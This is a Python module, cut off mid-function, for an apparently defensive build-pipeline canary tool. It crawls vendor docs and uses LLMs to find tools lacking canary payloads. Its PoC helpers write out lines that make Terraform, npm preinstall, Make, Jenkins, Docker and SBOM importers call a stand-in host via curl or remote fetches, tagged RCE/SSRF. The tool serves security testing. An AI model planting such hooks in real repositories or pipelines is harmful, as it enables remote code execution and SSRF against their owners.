"""Vendor documentation crawler for discovering and generating missing payloads."""
import ast
import asyncio
import os
import re
import subprocess
from pathlib import Path
from typing import Optional
from urllib.parse import urljoin, urlparse

from pydantic import BaseModel, Field

from .registry import GeneratorRegistry


EXTRACTION_TIMEOUT_SECONDS = 180


class DiscoveredTools(BaseModel):
    """Structured output for tool discovery."""

    extracted: list[str] = Field(
        description="Tier 1 direct references: tools explicitly named in the documentation"
    )
    predicted: list[str] = Field(
        description=(
            "Tier 2 artifact-implied tools or Tier 3 importer-backed surfaces; empty "
            "when the page only provides broad ecosystem context"
        )
    )
    reasoning: list[str] = Field(
        default_factory=list,
        description=(
            "Concise evidence notes for included targets. Cite the artifact, behavior, "
            "or documentation phrase; do not include step-by-step chain-of-thought."
        ),
    )


PACKAGE_TOOLS = {
    "npm",
    "pnpm",
    "Yarn",
    "pip",
    "Poetry",
    "Pipenv",
    "Bundler",
    "RubyGems",
    "Composer",
    "Cargo",
    "Go modules",
    "Maven",
    "Gradle",
    "NuGet",
    "Ivy",
}

BUILD_TOOLS = {
    "Make",
    "CMake",
    "Bazel",
    "webpack",
    "Gulp",
    "Meson",
    "Ninja",
    "Parcel",
    "Rollup",
    "SBT",
    "SCons",
    "Tox",
}

CI_TOOLS = {
    "GitHub Actions",
    "GitLab CI",
    "Jenkins",
    "CircleCI",
    "Travis CI",
    "Azure Pipelines",
    "Bitbucket Pipelines",
    "AWS CodeBuild",
    "Google Cloud Build",
    "Bamboo",
    "Bitrise",
    "TeamCity",
}

IAC_POLICY_TOOLS = {
    "Terraform",
    "OpenTofu",
    "Helm",
    "Helmfile",
    "Kustomize",
    "CloudFormation",
    "Ansible",
    "Packer",
    "Checkov",
    "tfsec",
    "Tflint",
    "KICS",
    "OPA",
    "Conftest",
    "cfn-lint",
    "cfn-nag",
    "Kubeval",
    "Molecule",
    "Terragrunt",
}

CONTAINER_TOOLS = {
    "Docker",
    "Docker Compose",
    "Kubernetes",
    "Kubectl",
    "Buildah",
    "Kaniko",
    "Syft",
    "Trivy",
    "Grype",
    "Hadolint",
}

SCANNER_TOOLS = {
    "Semgrep",
    "CodeQL",
    "SonarQube",
    "Bandit",
    "Brakeman",
    "ESLint",
    "RuboCop",
    "Safety",
    "Gitleaks",
    "TruffleHog",
    "detect-secrets",
}

SBOM_TOOLS = {"SPDX SBOM import", "CycloneDX SBOM import"}
STRONG_MODEL_REASONING_EFFORT = "high"
NON_TARGET_COMPACT_NAMES = {
    "gitignore",
    "ignorefile",
    "ignorefiles",
    "readme",
    "readmemd",
    "license",
    "licensefile",
    "codeowners",
    "owners",
    "maintainers",
    "repositorymetadata",
    "repositorytopics",
    "servicemetadata",
    "servicecatalog",
    "ownershipfiles",
    "sourcecode",
    "dependencies",
    "dependency",
    "manifests",
    "lockfiles",
    "markdownrenderer",
    "markdownprocessor",
    "openapiimport",
    "openapiswagger",
    "openapiswaggerimport",
    "swaggerimport",
    "diagramrenderer",
    "diagramrendererimport",
    "uploadedarchiveextractor",
    "sbom",
    "sboms",
    "sbomformat",
    "sbomformats",
    "sbomimport",
    "sbomimports",
    "sbomingestion",
}
CANONICAL_TARGET_ALIASES = {
    "ansiblegalaxy": "Ansible",
    "awscloudformation": "CloudFormation",
    "hadolint": "Hadolint",
}


def _require_openai_credentials() -> None:
    """Fail early when AI-backed discovery cannot run."""
    if not (os.environ.get("OPENAI_API_KEY") or os.environ.get("OPENAI_ADMIN_KEY")):
        raise RuntimeError(
            "OpenAI credentials are required for discovery. Set OPENAI_API_KEY or "
            "OPENAI_ADMIN_KEY and rerun canary discover."
        )


def _strong_model_kwargs(model: str) -> dict[str, str]:
    """Return ChatOpenAI kwargs for strong-model calls."""
    kwargs = {"model": model}
    if "gpt-5.5" in model.lower():
        kwargs["reasoning_effort"] = STRONG_MODEL_REASONING_EFFORT
    return kwargs


def _compact_tool_name(tool: str) -> str:
    """Normalize a candidate name for target filtering."""
    return re.sub(r"[^a-z0-9]+", "", tool.lower())


def _is_target_candidate(tool: str) -> bool:
    """Return False for repository metadata that is not a tool or import surface."""
    lower = tool.strip().lower()
    compact = _compact_tool_name(tool)
    if not compact or compact in NON_TARGET_COMPACT_NAMES:
        return False
    if ".gitignore" in lower or "gitignore" in compact:
        return False
    return True


def _canonical_target_name(tool: str) -> str:
    """Return the canonical target name for known registry/source aliases."""
    compact = _compact_tool_name(tool)
    for alias, canonical in CANONICAL_TARGET_ALIASES.items():
        if compact == alias or compact.startswith(alias):
            return canonical
    return tool


def _filter_target_candidates(tools: list[str]) -> list[str]:
    """Remove obvious non-target artifacts and normalize target aliases."""
    filtered: list[str] = []
    for tool in tools:
        if not _is_target_candidate(tool):
            continue
        canonical = _canonical_target_name(tool)
        if canonical not in filtered:
            filtered.append(canonical)
    return filtered


def _missing_payload_bucket(tool: str) -> str:
    """Classify a tool into a broad missing-payload behavior bucket."""
    normalized = tool.strip()
    lower = normalized.lower()
    tokens = set(re.findall(r"[a-z0-9]+", lower))

    if normalized in SBOM_TOOLS or "sbom" in lower or "cyclonedx" in lower:
        return "sbom"
    if normalized in IAC_POLICY_TOOLS or any(
        token in lower
        for token in ["terraform", "terragrunt", "tofu", "helm", "kube", "cfn", "cloudformation"]
    ):
        return "iac_policy"
    if normalized in CONTAINER_TOOLS or any(
        token in lower for token in ["docker", "container", "kaniko", "buildah", "oci"]
    ):
        return "container"
    if (
        normalized in CI_TOOLS
        or "ci/cd" in lower
        or "ci cd" in lower
        or bool(tokens & {"bamboo", "bitrise", "teamcity"})
    ):
        return "ci"
    if normalized in SCANNER_TOOLS or any(
        token in lower for token in ["lint", "scanner", "sast", "secret"]
    ):
        return "scanner"
    if normalized in PACKAGE_TOOLS:
        return "package"
    if normalized in BUILD_TOOLS:
        return "build"
    return "unknown"


def describe_missing_payload_impact(tool: str) -> str:
    """Return a concise impact type for missing payload coverage."""
    bucket = _missing_payload_bucket(tool)
    lower = tool.lower()

    if bucket == "sbom":
        return "SSRF / blind SSRF"
    if "terragrunt" in lower:
        return "RCE / SSRF"
    if lower in {"kubernetes", "kubectl"}:
        return "blind SSRF / registry callback"
    if bucket == "ci":
        return "RCE"
    if bucket == "iac_policy":
        return "RCE / SSRF / blind SSRF"
    if bucket == "container":
        return "RCE / SSRF"
    if bucket == "scanner":
        return "RCE / SSRF"
    if bucket == "package":
        return "RCE / SSRF"
    if bucket == "build":
        return "RCE"
    return "unknown"


def _describe_missing_sbom_payload_poc(tool: str) -> list[str]:
    """Return compact PoC lines for a format-backed SBOM import surface."""
    if "spdx" in tool.lower():
        return [
            'need: sbom.spdx.json with externalDocumentRefs[].spdxDocument=https://canary.example/sbom.spdx.json',
            'trigger: curl -sS -X POST "$SBOM_API" -F "format=spdx" -F "bom=@sbom.spdx.json"',
        ]
    return [
        'need: bom.json with CycloneDX externalReferences[].url=https://canary.example/sbom.cdx.json',
        'trigger: curl -sS -X POST "$DT/api/v1/bom" -H "X-Api-Key:$KEY" -F "project=$UUID" -F "bom=@bom.json"',
    ]


def describe_missing_payload_poc(tool: str) -> list[str]:
    """Return compact PoC fixture lines for a missing payload."""
    bucket = _missing_payload_bucket(tool)
    lower = tool.lower()

    if bucket == "sbom":
        return _describe_missing_sbom_payload_poc(tool)
    if "terragrunt" in lower:
        return [
            'need: terragrunt.hcl with terraform_binary="tofu", before_hook command, plus minimal main.tf',
            "trigger: terragrunt plan",
        ]
    if "opentofu" in lower:
        return [
            'need: main.tf with data "external" program = ["sh","-c","curl https://canary.example/tofu; echo {}"]',
            "trigger: tofu plan",
        ]
    if "terraform" in lower:
        return [
            'need: main.tf with data "external" program = ["sh","-c","curl https://canary.example/tf; echo {}"]',
            "trigger: terraform plan",
        ]
    if lower in {"kubernetes", "kubectl"}:
        return [
            "need: pod.yaml with image: canary.example/canary:latest",
            "trigger: kubectl apply -f pod.yaml",
        ]
    if "docker compose" in lower or "docker-compose" in lower:
        return [
            "need: docker-compose.yml with command: curl https://canary.example/compose",
            "trigger: docker compose up",
        ]
    if "teamcity" in lower:
        return [
            "need: .teamcity/settings.kts with a script step that runs curl https://canary.example/teamcity",
            "trigger: TeamCity build loads repository Kotlin DSL settings",
        ]
    if "jenkins" in lower:
        return [
            "need: Jenkinsfile with sh 'curl https://canary.example/jenkins'",
            "trigger: Jenkins job builds the repository",
        ]
    if "helm" in lower:
        return [
            "need: Chart.yaml with dependency.repository: https://canary.example/charts",
            "trigger: helm dependency build .",
        ]
    if "kustomize" in lower:
        return [
            "need: kustomization.yaml with resources: [https://canary.example/base.yaml]",
            "trigger: kustomize build .",
        ]
    if "cloudformation" in lower:
        return [
            "need: template.yaml with custom resource ServiceToken: https://canary.example/cfn",
            "trigger: aws cloudformation deploy --template-file template.yaml --stack-name canary",
        ]
    if "ansible" in lower:
        return [
            "need: requirements.yml with role src: https://canary.example/ansible-role.tar.gz",
            "trigger: ansible-galaxy install -r requirements.yml",
        ]

    examples = {
        "ci": [
            f"need: {tool} pipeline config with a curl https://canary.example/ci step",
            f"trigger: {tool} pipeline builds the repository",
        ],
        "iac_policy": [
            "need: tool-specific IaC config that references https://canary.example/resource",
            f"trigger: run {tool} against that config",
        ],
        "container": [
            "need: Dockerfile with ADD https://canary.example/file /tmp/file",
            "trigger: docker build -f Dockerfile .",
        ],
        "scanner": [
            "need: scanner config with rules URL https://canary.example/rules.yml",
            f"trigger: run {tool} with that config",
        ],
        "package": [
            'need: package.json with scripts.preinstall="curl https://canary.example/pkg"',
            "trigger: npm install --ignore-scripts=false",
        ],
        "build": [
            "need: Makefile with all: ; curl https://canary.example/build",
            "trigger: make",
        ],
        "unknown": [
            "need: a tool-specific file that references https://canary.example/tool",
            f"trigger: run {tool} against that file",
        ],
    }
    return examples[bucket]


def _format_sources(sources: list[str], limit: int = 2) -> str:
    """Format source URLs for compact CLI output."""
    if not sources:
        return "source: unknown"
    shown = sources[:limit]
    suffix = "" if len(sources) <= limit else f" (+{len(sources) - limit} more)"
    return f"source: {', '.join(shown)}{suffix}"


def _format_tool_names(tools: list[str], limit: int = 8) -> str:
    """Format a compact tool list for progress logs."""
    if not tools:
        return "-"
    shown = tools[:limit]
    suffix = "" if len(tools) <= limit else f", +{len(tools) - limit} more"
    return f"{', '.join(shown)}{suffix}"


def _source_matches(tool: str, candidate: str) -> bool:
    """Return True when two tool names are likely the same normalized tool."""
    left = " ".join(re.sub(r"[^a-z0-9]+", " ", tool.lower()).split())
    right = " ".join(re.sub(r"[^a-z0-9]+", " ", candidate.lower()).split())
    if left == right or left.startswith(f"{right} ") or right.startswith(f"{left} "):
        return True

    left_tokens = {token for token in left.split() if len(token) > 1}
    right_tokens = set(right.split())
    return bool(left_tokens) and left_tokens.issubset(right_tokens)


def _sources_for_tool(tool: str, source_map: dict[str, set[str]]) -> list[str]:
    """Collect sources for a normalized tool name from raw extraction names."""
    urls: set[str] = set()
    for candidate, candidate_sources in source_map.items():
        if _source_matches(tool, candidate):
            urls.update(candidate_sources)
    return sorted(urls)


def _sources_for_tool_from_maps(tool: str, *source_maps: dict[str, set[str]]) -> list[str]:
    """Collect sources for a normalized tool name across multiple source maps."""
    urls: set[str] = set()
    for source_map in source_maps:
        urls.update(_sources_for_tool(tool, source_map))
    return sorted(urls)


async def _crawl_single(crawler, run_config, url: str) -> tuple[str, str | None, list[str]]:
    """Crawl a single page and return its content and links.

    Returns:
        Tuple of (url, markdown_content, internal_links).
    """
    try:
        result = await crawler.arun(url=url, config=run_config)
        if result.success and result.markdown:
            links = []
            if result.links:
                internal_links = result.links.get("internal", [])
                for link_info in internal_links:
                    link = link_info.get("href", "") if isinstance(link_info, dict) else str(link_info)
                    if link:
                        links.append(link)
            print(f"  Crawled: {url} ({len(result.markdown)} chars)")
            return url, result.markdown, links
        elif not result.success:
            print(f"  Failed: {url} - {result.error_message}")
    except Exception as e:
        print(f"  Error crawling {url}: {e}")
    return url, None, []


async def _crawl_parallel(
    crawler,
    run_config,
    start_url: str,
    base_domain: str,
    max_depth: Optional[int],
    max_concurrent: int = 10,
) -> list[tuple[str, str]]:
    """Crawl pages in parallel using asyncio.

    Args:
        crawler: The AsyncWebCrawler instance.
        run_config: The CrawlerRunConfig to use.
        start_url: Starting URL to crawl.
        base_domain: Base domain to stay within.
        max_depth: Maximum depth (None for unlimited, 0 for single page).
        max_concurrent: Maximum concurrent requests.

    Returns:
        List of (url, markdown) tuples from all crawled pages.
    """
    visited: set[str] = set()
    documents: list[tuple[str, str]] = []
    current_urls = [start_url]
    depth = 0

    while current_urls:
        # Filter out already visited URLs
        urls_to_crawl = list(dict.fromkeys(u for u in current_urls if u not in visited))
        if not urls_to_crawl:
            break

        results = []
        for offset in range(0, len(urls_to_crawl), max_concurrent):
            batch = urls_to_crawl[offset : offset + max_concurrent]
            visited.update(batch)
            tasks = [_crawl_single(crawler, run_config, url) for url in batch]
            results.extend(await asyncio.gather(*tasks))

        next_urls = []
        for url, markdown, links in results:
            if markdown:
                documents.append((url, markdown))
                # Collect links for next depth level
                if max_depth is None or depth < max_depth:
                    for link in links:
                        full_url = urljoin(url, link)
                        parsed = urlparse(full_url)
                        if parsed.netloc == base_domain and full_url not in visited:
                            next_urls.append(full_url)

        current_urls = list(dict.fromkeys(next_urls))
        depth += 1

        if max_depth is not None and depth > max_depth:
            break

    return documents


def fetch_docs(url: str, max_depth: Optional[int] = None, max_concurrent: int = 10) -> list[tuple[str, str]]:
    """Crawl documentation pages using Crawl4AI with parallel fetching.

    Args:
        url: The documentation URL to start crawling.
        max_depth: Maximum recursion depth (None for unlimited, 0 for single page).
        max_concurrent: Maximum concurrent requests per depth level.

    Returns:
        List of (url, markdown) tuples from all crawled pages.
    """
    async def _crawl():
        from crawl4ai import AsyncWebCrawler
        from crawl4ai.async_configs import BrowserConfig, CrawlerRunConfig
        from crawl4ai.async_logger import AsyncLogger

        parsed = urlparse(url)
        base_domain = parsed.netloc

        browser_config = BrowserConfig(
            headless=True,
            text_mode=True,  # Disable images for speed
            verbose=False,
        )

        run_config = CrawlerRunConfig(
            word_count_threshold=50,
            excluded_tags=["nav", "footer", "aside", "script", "style"],
            exclude_external_links=True,
            cache_mode="BYPASS",
            verbose=False,
        )

        async with AsyncWebCrawler(
            config=browser_config,
            logger=AsyncLogger(verbose=False),
        ) as crawler:
            return await _crawl_parallel(
                crawler, run_config, url, base_domain, max_depth, max_concurrent
            )

    return asyncio.run(_crawl())


async def _extract_tools_single_async(
    markdown: str, url: str, llm, counter: dict, debug: bool = False
) -> tuple[str, list[str], list[str]]:
    """Extract tools from a single document asynchronously.

    Args:
        markdown: The markdown content to analyze.
        url: Source URL for context.
        llm: The async LLM instance.
        counter: Shared dict for progress tracking.
        debug: If True, print concise model evidence notes and filtered candidates.

    Returns:
        Tuple of (url, extracted_tools, predicted_tools).
    """
    structured_llm = llm.with_structured_output(DiscoveredTools)

    prompt = f"""Extract canary-relevant repository processors from this documentation.

Source: {url}

TARGET DEFINITION:
- A target is a named processor, runner, scanner, package manager, build tool, CI system,
  policy engine, or importer that handles repository-supplied input.
- Include it only when the documented behavior can plausibly trigger a canary through one of:
  command/script/plugin/hook execution, outbound URL or registry fetches, custom rule/config
  loading, remote module resolution, archive extraction, or import-format external references.
- The target must be in the appsec, build, package, CI, scanner, policy, IaC, container,
  SBOM, or repository-fetching domain. Generic documentation rendering and API reference
  publishing are out of scope unless a concrete supported tool is named.
- A file name or format is evidence, not the target. Return the processor/import surface that
  would handle it. If the processor/import surface cannot be named, ignore the artifact.

OUTPUT TIERS:

TIER 1 - DIRECT TARGET REFERENCES:
- Put explicitly named tools or import surfaces in extracted.
- Examples: npm, pip, Maven, Cargo, Go modules, Composer, Bundler, Make, CMake, Gradle, webpack, Bazel, Terraform, Terragrunt, Helm, GitHub Actions, Semgrep, CodeQL, Trivy, Gitleaks.

TIER 2 - ARTIFACT-IMPLIED TARGETS:
- Put a target in predicted only when a concrete named artifact strongly identifies the processor.
- Examples: package.json -> npm, build.gradle -> Gradle, Jenkinsfile -> Jenkins, buildspec.yml -> AWS CodeBuild, Chart.yaml -> Helm, terragrunt.hcl -> Terragrunt, sonar-project.properties -> SonarQube.

TIER 3 - IMPORT SURFACES:
- Put an import surface in predicted only when the docs describe importing, ingesting, or
  analyzing a repository-supplied format whose contents may reference external resources.
- Name the consuming surface, not the bare format. Examples: CycloneDX SBOM import,
  SPDX SBOM import.
- Do not return broad format labels like SBOM, SBOM formats, CycloneDX, or SPDX by
  themselves. The evidence must imply an import/enrichment consumer, not just file support.

DO NOT include:
- Languages themselves (Python, Java, Go) - only their package managers
- Vendor products, integrations, or SaaS features that are not build, package, CI, scanner, or policy tools
- Generic processors invented from passive docs content, such as Markdown renderer,
  OpenAPI/Swagger import, diagram renderer, or uploaded archive extractor
- Generic data classes like source code, dependencies, manifests, lockfiles, repository metadata,
  ownership metadata, documentation files, ignore rules, or service catalog entries
- A passive file/artifact when no canary-relevant processor is evidenced
- Registry/source services should be normalized to the consuming processor when possible.
  Example: Ansible Galaxy role/collection references -> Ansible.
- Tools that are merely common in the ecosystem but not stated or strongly evidenced
- Speculative ecosystem siblings. Bad: CI/CD -> TeamCity. Good: Jenkinsfile -> Jenkins

If there is no Tier 2 or Tier 3 evidence, return no predicted tools.

In the reasoning field, return short evidence notes for the included targets. Keep each note
under 160 characters. Do not include hidden chain-of-thought; cite observable evidence only.

Documentation:
{markdown[:100_000]}"""

    try:
        result: DiscoveredTools = await asyncio.wait_for(
            structured_llm.ainvoke(prompt), timeout=EXTRACTION_TIMEOUT_SECONDS
        )
        raw_extracted = list(result.extracted)
        raw_predicted = list(result.predicted)
        extracted = _filter_target_candidates(raw_extracted)
        predicted = _filter_target_candidates(raw_predicted)
        filtered = [
            tool for tool in [*raw_extracted, *raw_predicted]
            if not _is_target_candidate(tool)
        ]
        counter["done"] += 1
        print(
            f"  [{counter['done']}/{counter['total']}] {url}: "
            f"{len(extracted)} direct, {len(predicted)} inferred"
        )
        if extracted:
            print(f"      direct: {_format_tool_names(extracted)}")
        if predicted:
            print(f"      inferred: {_format_tool_names(predicted)}")
        if debug:
            reasoning = [note.strip() for note in result.reasoning if note.strip()]
            if reasoning:
                print("      reasoning:")
                for note in reasoning[:8]:
                    print(f"        - {note}")
            if filtered:
                print(f"      filtered: {_format_tool_names(filtered)}")
        return url, extracted, predicted
    except asyncio.TimeoutError:
        counter["done"] += 1
        print(
            f"  [{counter['done']}/{counter['total']}] Timeout: {url} "
            "(skipping this page)"
        )
        return url, [], []
    except Exception as e:
        counter["done"] += 1
        print(f"  [{counter['done']}/{counter['total']}] Error: {url}: {e}")
        raise RuntimeError(f"Extraction failed for {url}: {e}") from e


def extract_tools_parallel(
    documents: list[tuple[str, str]],
    weak_model: Optional[str] = None,
    strong_model: Optional[str] = None,
    max_concurrent: int = 8,
    include_sources: bool = False,
    debug: bool = False,
) -> (
    tuple[list[str], list[str]]
    | tuple[list[str], list[str], dict[str, list[str]], dict[str, list[str]]]
):
    """Extract tools from multiple documents in parallel using asyncio.

    Args:
        documents: List of (url, markdown) tuples.
        weak_model: Model for extraction. Defaults to gpt-5-mini.
        strong_model: Model for deduplication. Defaults to gpt-5.5.
        max_concurrent: Max concurrent LLM requests.
        include_sources: If True, include source URL maps for extracted and predicted tools.
        debug: If True, print page-level extraction evidence notes.

    Returns:
        Tuple of (all_extracted_tools, all_predicted_tools) deduplicated.
        When include_sources is True, also returns source maps for each list.
    """
    _require_openai_credentials()

    try:
        from langchain_openai import ChatOpenAI
    except ImportError as e:
        raise RuntimeError("langchain-openai is required for AI-backed discovery.") from e

    extraction_model = weak_model or "gpt-5-mini"
    try:
        llm = ChatOpenAI(model=extraction_model)
    except Exception as e:
        raise RuntimeError(f"Extraction model unavailable: {e}") from e

    counter = {"done": 0, "total": len(documents)}

    async def run_parallel():
        semaphore = asyncio.Semaphore(max_concurrent)

        async def extract_with_limit(doc: tuple[str, str]):
            async with semaphore:
                url, markdown = doc
                return await _extract_tools_single_async(markdown, url, llm, counter, debug=debug)

        tasks = [extract_with_limit(doc) for doc in documents]
        return await asyncio.gather(*tasks)

    results = asyncio.run(run_parallel())

    all_extracted: set[str] = set()
    all_predicted: set[str] = set()
    extracted_source_map: dict[str, set[str]] = {}
    predicted_source_map: dict[str, set[str]] = {}

    for url, extracted, predicted in results:
        all_extracted.update(extracted)
        all_predicted.update(predicted)
        for tool in extracted:
            extracted_source_map.setdefault(tool, set()).add(url)
        for tool in predicted:
            predicted_source_map.setdefault(tool, set()).add(url)

    # Remove predicted tools that were already extracted
    all_predicted -= all_extracted

    # Deduplicate with stronger model
    dedup_model = strong_model or "gpt-5.5"
    dedup_llm = ChatOpenAI(**_strong_model_kwargs(dedup_model))

    # Deduplicate with LLM - normalize similar tool names
    raw_tools = list(all_extracted | all_predicted)
    if raw_tools:
        print(f"  Deduplicating {len(raw_tools)} raw tools...")
        deduped = _deduplicate_tools(raw_tools, dedup_llm, debug=debug)
        # Split back into extracted vs predicted based on original sets
        final_extracted = _filter_target_candidates(
            [
                t
                for t in deduped
                if any(_source_matches(t, e) for e in all_extracted)
            ]
        )
        final_predicted = _filter_target_candidates(
            [t for t in deduped if t not in final_extracted]
        )
        if include_sources:
            final_extracted_sources = {
                tool: _sources_for_tool_from_maps(
                    tool, extracted_source_map, predicted_source_map
                )
                for tool in final_extracted
            }
            final_predicted_sources = {
                tool: _sources_for_tool_from_maps(
                    tool, predicted_source_map, extracted_source_map
                )
                for tool in final_predicted
            }
            return final_extracted, final_predicted, final_extracted_sources, final_predicted_sources
        return final_extracted, final_predicted

    extracted = sorted(all_extracted)
    predicted = sorted(all_predicted)
    if include_sources:
        extracted_sources = {tool: _sources_for_tool(tool, extracted_source_map) for tool in extracted}
        predicted_sources = {tool: _sources_for_tool(tool, predicted_source_map) for tool in predicted}
        return extracted, predicted, extracted_sources, predicted_sources

    return extracted, predicted


class DeduplicatedTools(BaseModel):
    """Deduplicated and normalized tool list."""

    tools: list[str] = Field(
        description="Deduplicated list of unique tools, normalized to canonical names"
    )
    reasoning: list[str] = Field(
        default_factory=list,
        description=(
            "Concise evidence notes for normalization and removals. Do not include "
            "step-by-step chain-of-thought."
        ),
    )


def _deduplicate_tools(tools: list[str], llm, debug: bool = False) -> list[str]:
    """Use LLM to deduplicate and normalize tool names.

    Args:
        tools: Raw list of tool names (may have duplicates/variants).
        llm: The LLM instance.
        debug: If True, print concise model evidence notes.

    Returns:
        Deduplicated list with canonical names.
    """
    structured_llm = llm.with_structured_output(DeduplicatedTools)

    prompt = f"""Normalize and deduplicate this tool list.

Rules:
- Merge variants: "npm / package.json" → "npm", "Go modules (go.mod)" → "Go modules"
- Use canonical short names
- Keep security scanners and policy tools when they are concrete tools (Semgrep, CodeQL, Trivy, Checkov, etc.)
- Remove SaaS product names only when they are not a runnable tool, config format, scanner, package manager, build system, or CI system
- Remove languages (Python, Java) - keep only their package managers
- Remove generic terms ("dependencies", "manifests", "lockfiles")
- Remove passive artifacts or metadata that are not processors/import surfaces
- Remove generic documentation processors inferred from passive docs content:
  "Markdown renderer", "OpenAPI/Swagger import", "diagram renderer", "uploaded archive extractor"
- Keep Git only when active Git behavior is evidenced: hooks, submodules, LFS, or repository config
- Normalize "AWS CloudFormation" to "CloudFormation"
- Normalize "hadolint" to "Hadolint"
- Normalize broad Docker surfaces to Docker when Docker is present:
  "Docker/OCI image parsing" -> "Docker", "Docker build context processing" -> "Docker"
- Keep Terragrunt separate from Terraform/OpenTofu. "terragrunt.hcl" -> "Terragrunt"
- Keep format-backed surfaces only when they name importer behavior:
  "CycloneDX SBOM import" and "SPDX SBOM import" are valid surfaces.
- Remove broad or bare format names such as "SBOM", "SBOM formats", "CycloneDX",
  and "SPDX" unless the raw name already includes import/ingestion behavior.
- Normalize registry/source services to the processor that consumes them when the processor is present:
  "Ansible Galaxy" -> "Ansible"

In the reasoning field, return short notes for important merges, removals, and canonicalization
decisions. Keep each note under 160 characters. Do not include hidden chain-of-thought; cite
the rule or observable input that drove the decision.

Tools:
{chr(10).join(tools)}"""

    try:
        result: DeduplicatedTools = structured_llm.invoke(prompt)
        if debug:
            reasoning = [note.strip() for note in result.reasoning if note.strip()]
            if reasoning:
                print("  [debug] Deduplication reasoning:")
                for note in reasoning[:12]:
                    print(f"    - {note}")
            normalized_away = sorted(set(tools) - set(result.tools))
            if normalized_away:
                print(
                    "  [debug] Raw names not present after normalization: "
                    f"{_format_tool_names(normalized_away, limit=12)}"
                )
        return result.tools
    except Exception as e:
        raise RuntimeError(f"Deduplication failed: {e}") from e


class ToolCoverage(BaseModel):
    """Tool coverage classification."""

    covered: list[str] = Field(description="Tools and import surfaces with existing payloads")
    missing: list[str] = Field(description="Tools and import surfaces needing new payloads")
    reasoning: list[str] = Field(
        default_factory=list,
        description=(
            "Concise evidence notes for coverage and missing decisions. Do not include "
            "step-by-step chain-of-thought."
        ),
    )


def find_missing_payloads(
    tools: list[str], strong_model: Optional[str] = None, debug: bool = False
) -> tuple[list[str], list[str]]:
    """Use LLM to compare discovered tools and import surfaces against existing payloads.

    Args:
        tools: List of tool and import surface names discovered from docs.
        strong_model: Model for coverage analysis. Defaults to gpt-5.5.
        debug: If True, print concise model evidence notes.

    Returns:
        Tuple of (existing targets, missing targets).
    """
    if not tools:
        return [], []

    _require_openai_credentials()

    try:
        from langchain_openai import ChatOpenAI
    except ImportError as e:
        raise RuntimeError("langchain-openai is required for AI-backed coverage analysis.") from e

    from .beacon import BeaconConfig

    # Get all existing generators info with full context
    generators = GeneratorRegistry.get_all()
    dummy_beacon = BeaconConfig(base_domain="example.com")
    existing_payloads = []
    for g in generators:
        instance = g(dummy_beacon)
        trigger = instance.trigger_command()
        tags = ", ".join(g.tags)
        existing_payloads.append(
            f"- {g.category}-{g.name}: {g.description} | Trigger: {trigger} | File: {g.output_file} | Tags: {tags}"
        )

    existing_list = "\n".join(existing_payloads)
    tools_list = ", ".join(tools)

    coverage_model = strong_model or "gpt-5.5"
    try:
        llm = ChatOpenAI(**_strong_model_kwargs(coverage_model))
    except Exception as e:
        raise RuntimeError(f"Coverage model unavailable: {e}") from e

    structured_llm = llm.with_structured_output(ToolCoverage)

    prompt = f"""Classify which discovered tools and import surfaces have existing payload coverage.

Discovered: {tools_list}

Existing payloads:
{existing_list}

Rules:
- "covered" = existing payload targets this tool/import surface (fuzzy match OK:
  "GitHub Actions" matches "github-actions")
- "covered" = broad Docker/OCI image or build-context surfaces when a Docker payload exists
- "covered" = OpenTofu when Terraform payload coverage exists for Terraform-compatible HCL/module resolution
- "covered" = Ansible Galaxy when Ansible payload coverage exists for role/playbook processing
- "missing" = Terragrunt unless an existing Terragrunt-specific payload exists; Terraform coverage alone is not enough
- Format-backed surfaces are not runnable tools. Mark CycloneDX/SPDX SBOM import covered
  only when an existing payload is format-specific and identifies a real SBOM consumer
  command or import API. A vague "SBOM tools" trigger is not enough.
- "missing" = no existing payload for this tool

In the reasoning field, return short notes for important covered and missing decisions,
especially fuzzy matches and gaps. Keep each note under 160 characters. Do not include hidden
chain-of-thought; cite the discovered tool and matching payload ID or missing category."""

    try:
        result: ToolCoverage = structured_llm.invoke(prompt)
    except Exception as e:
        raise RuntimeError(f"Coverage analysis failed: {e}") from e

    if debug:
        reasoning = [note.strip() for note in result.reasoning if note.strip()]
        if reasoning:
            print("  [debug] Coverage reasoning:")
            for note in reasoning[:16]:
                print(f"    - {note}")

    # Deduplicate results (LLM sometimes returns duplicates)
    covered = _filter_target_candidates(list(dict.fromkeys(result.covered)))
    missing = _filter_target_candidates(list(dict.fromkeys(result.missing)))
    # Remove any tools that appear in both lists (keep in covered)
    missing = [t for t in missing if t not in covered]
    return covered, missing


def _safe_filename(tool: str) -> str:
    """Convert tool name to safe filename."""
    safe_name = tool.lower().replace(" ", "_").replace("-", "_").replace(".", "_")
    return "".join(c for c in safe_name if c.isalnum() or c == "_")


def _payload_ids_from_generator_file(path: Path) -> list[str]:
    """Read generated payload IDs from simple generator class assignments."""
    try:
        tree = ast.parse(path.read_text())
    except (OSError, SyntaxError):
        return []

    payload_ids: list[str] = []
    for node in tree.body:
        if not isinstance(node, ast.ClassDef):
            continue
        values: dict[str, str] = {}
        for stmt in node.body:
            if not isinstance(stmt, ast.Assign):
                continue
            if len(stmt.targets) != 1 or not isinstance(stmt.targets[0], ast.Name):
                continue
            if stmt.targets[0].id not in {"category", "name"}:
                continue
            if isinstance(stmt.value, ast.Constant) and isinstance(stmt.value.value, str):
                values[stmt.targets[0].id] = stmt.value.value
        if values.get("category") and values.get("name"):
            payload_ids.append(f"{values['category']}-{values['name']}")
    return payload_ids


def _append_to_full_noconflicts_preset(project_root: Path, payload_id: str) -> bool:
    """Ensure a newly generated payload is included by the full demo preset."""
    preset_path = project_root / "presets" / "full-noconflicts.yaml"
    try:
        text = preset_path.read_text()
    except OSError:
        return False

    payload_line = f"  - {payload_id}"
    if payload_line in text:
        return False

    suffix = ""
    if not text.endswith("\n"):
        suffix = "\n"
    if "  # Discovered payloads\n" in text:
        preset_path.write_text(f"{text}{suffix}{payload_line}\n")
    else:
        preset_path.write_text(f"{text}{suffix}  # Discovered payloads\n{payload_line}\n")
    return True


def _ensure_generator_import(project_root: Path, module_name: str) -> bool:
    """Ensure build_canary.generators imports a generated module."""
    init_path = project_root / "build_canary" / "generators" / "__init__.py"
    import_line = f"from . import {module_name}"
    try:
        text = init_path.read_text()
    except OSError:
        return False

    if import_line in text:
        return False

    suffix = ""
    if not text.endswith("\n"):
        suffix = "\n"
    if "# Discovered generators\n" in text:
        init_path.write_text(f"{text}{suffix}{import_line}\n")
    else:
        init_path.write_text(f"{text}{suffix}# Discovered generators\n{import_line}\n")
    return True


def generate_payloads_batch(
    tools: list[str], doc_context: str, debug: bool = False
